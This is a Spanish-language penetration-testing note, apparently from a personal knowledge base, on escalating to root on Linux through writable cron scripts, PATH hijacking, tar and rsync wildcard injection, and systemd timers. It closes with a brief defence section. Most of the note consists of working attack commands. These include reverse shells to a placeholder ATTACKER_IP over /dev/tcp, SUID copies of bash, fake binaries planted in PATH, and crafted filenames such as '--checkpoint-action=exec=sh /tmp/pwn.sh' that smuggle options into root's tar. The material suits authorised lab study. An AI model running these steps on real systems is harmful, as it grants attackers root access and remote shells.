---
tags: [pentest, privesc, linux, cron, path, wildcards]
---

# Cron, PATH y Wildcards

Tres vías clásicas de escalada local en Linux, **solo en labs o scope autorizado**.

## 1. Scripts de cron editables

```sh
crontab -l; cat /etc/crontab; ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly
systemctl list-timers --all
# Buscar scripts ejecutados por root que mi usuario puede modificar:
for f in $(grep -rhoE '/[a-zA-Z0-9_./-]+\.(sh|py|pl)' /etc/cron* /etc/crontab 2>/dev/null | sort -u); do
  [ -e "$f" ] && ls -la "$f"
done
```

Si un script root es **writable** (o su directorio lo es), añade al final:

```sh
/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
# o: cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
```

## 2. PATH hijacking

Si un cron (o servicio root) llama a un comando **sin ruta absoluta** (`backup.sh`, `python`, `curl`) y existe un directorio anterior en `PATH` donde puedes escribir:

```sh
# Ver PATH del cron
grep -i '^PATH' /etc/crontab /etc/cron.d/* /etc/environment
# Crear binario falso en directorio writable del PATH
mkdir -p /tmp/attacker
cat > /tmp/attacker/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /tmp/attacker/backup
# Si PATH del cron incluye /tmp/attacker antes que /usr/bin, al siguiente tick:
/tmp/rootbash -p
```

También aplica a `sudo` si `secure_path` no está fijado y a scripts propios con `.` en PATH.

## 3. Inyección de wildcards (`tar`, `rsync`, `chown`, `chmod`)

Cuando root ejecuta algo como:

```cron
* * * * * root cd /home/user && tar -czf /backup/backup.tar.gz *
```

El `*` se expande a **nombres de archivo**, y `tar` interpreta opciones que empiecen por `-`:

```sh
# En el directorio del wildcard:
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' > /tmp/pwn.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh /tmp/pwn.sh'
# Alternativa clásica:
touch -- '--checkpoint-action=exec=/tmp/pwn.sh'

# Para rsync con wildcard:
touch -- '-e sh /tmp/pwn.sh'   # (según versión/argv)
```

Al siguiente tick, `tar` ejecuta `/tmp/pwn.sh` **como root**.

Otras variantes:
- `chown -R user:group *` → `touch -- '--reference=/etc/shadow'` (no da root directo, pero manipula permisos).
- `rm *` → `touch -- '--no-preserve-root'` (no abusa de nada, solo ilustra el riesgo).
- `find . -name '*.log' -delete` con nombres que empiezan por `-`.

## 4. `systemd` timers y servicios

```sh
systemctl list-timers --all
cat /etc/systemd/system/*.timer /usr/lib/systemd/system/*.timer 2>/dev/null
# Si un timer dispara un service con ExecStart editable → mismo patrón que cron
# Un usuario puede crear servicios en ~/.config/systemd/user/ (solo como su usuario)
```

## 5. Observación en vivo con `pspy`

```sh
# Sin root, muestra cada proceso lanzado por root (cron, timers, scripts)
./pspy64 -pf -i 1000
# Ideal para descubrir rutas y comandos exactos antes de abusar del wildcard
```

## Defensa

```bash
# Cron con PATH absoluto y sin comandos relativos
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
* * * * * root /usr/bin/tar -czf /backup/backup.tar.gz -C /home/user .
# Usar '--' para terminar opciones: tar ... -- *
# Permisos: 750 root:root en /etc/cron* y scripts invocados
# No permitir escritura de usuarios en /etc/cron.d, /var/spool/cron
```

Ver [[07-PRIVESC-LINUX/Linux Enumeration Commands|Enumeration Commands]] y [[07-PRIVESC-LINUX/Linux Privilege Escalation Checklist|Checklist]].
